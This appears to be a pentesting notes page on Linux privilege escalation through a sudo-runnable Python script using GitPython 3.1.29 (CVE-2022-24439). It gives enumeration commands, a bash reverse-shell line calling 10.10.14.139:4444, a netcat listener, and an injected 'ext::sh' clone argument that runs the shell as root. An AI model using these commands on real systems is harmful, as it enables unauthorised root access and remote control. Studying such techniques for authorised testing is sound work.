---
title: "Sudo GitPython Abuse | Linux Privilege Escalation"
description: >-
  Sudo (GitPython) notes for Linux privilege escalation, with enumeration steps, exploitation examples, and reporting-focused validation.
icon: terminal
layout:
  title:
    visible: true
---

# Sudo GitPython

## What It Is

Sudoers privilege escalation starts with the commands a user can run through `sudo`. Misconfigured binaries, unsafe script arguments, symlink handling, and vulnerable sudo versions can turn limited sudo rights into a root shell. This specific page focuses on **Sudo (GitPython)** and keeps the exploitation flow practical: identify the condition, validate it safely, then run the smallest payload needed to prove impact.

## Enumeration

Start by confirming the local context and the exact misconfiguration before running the exploit path.

```bash
sudo -l
sudo --version
```

## Examples
By running the `sudo -l` command, we discover that we can run a script as **root**.

<figure><img src="../../.gitbook/assets/image (1470).png" alt=""><figcaption></figcaption></figure>

A vulnerable version of the Git library, identified by the `clone_from` function, is present. By displaying the list of Python packages with `pip3 list`, we notice that **GitPython 3.1.29** is installed, a version known for vulnerability **CVE-2022-24439**, which allows arbitrary code execution. This flaw can be exploited as follows:

<figure><img src="../../.gitbook/assets/image (1471).png" alt=""><figcaption></figcaption></figure>

{% embed url="https://github.com/gitpython-developers/GitPython/issues/1515" %}

We will create an exploit script in the temporary directory to get a shell reverse:

```bash
bash -i >& /dev/tcp/10.10.14.139/4444 0>&1
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/image (1475).png" alt=""><figcaption></figcaption></figure></div>

Then, on our machine, we listen to port 4444 using **netcat**

<figure><img src="../../.gitbook/assets/image (1474).png" alt="" width="502"><figcaption></figcaption></figure>

Finally, we run the binary with **sudo**, adding our payload:

```
ext::sh -c bash% /tmp/shell
```

{% code overflow="wrap" fullWidth="true" %}
```bash
sudo /usr/bin/python3 /opt/internal_apps/clone_changes/clone_prod_change.py 'ext::sh -c bash% /tmp/shell'
```
{% endcode %}
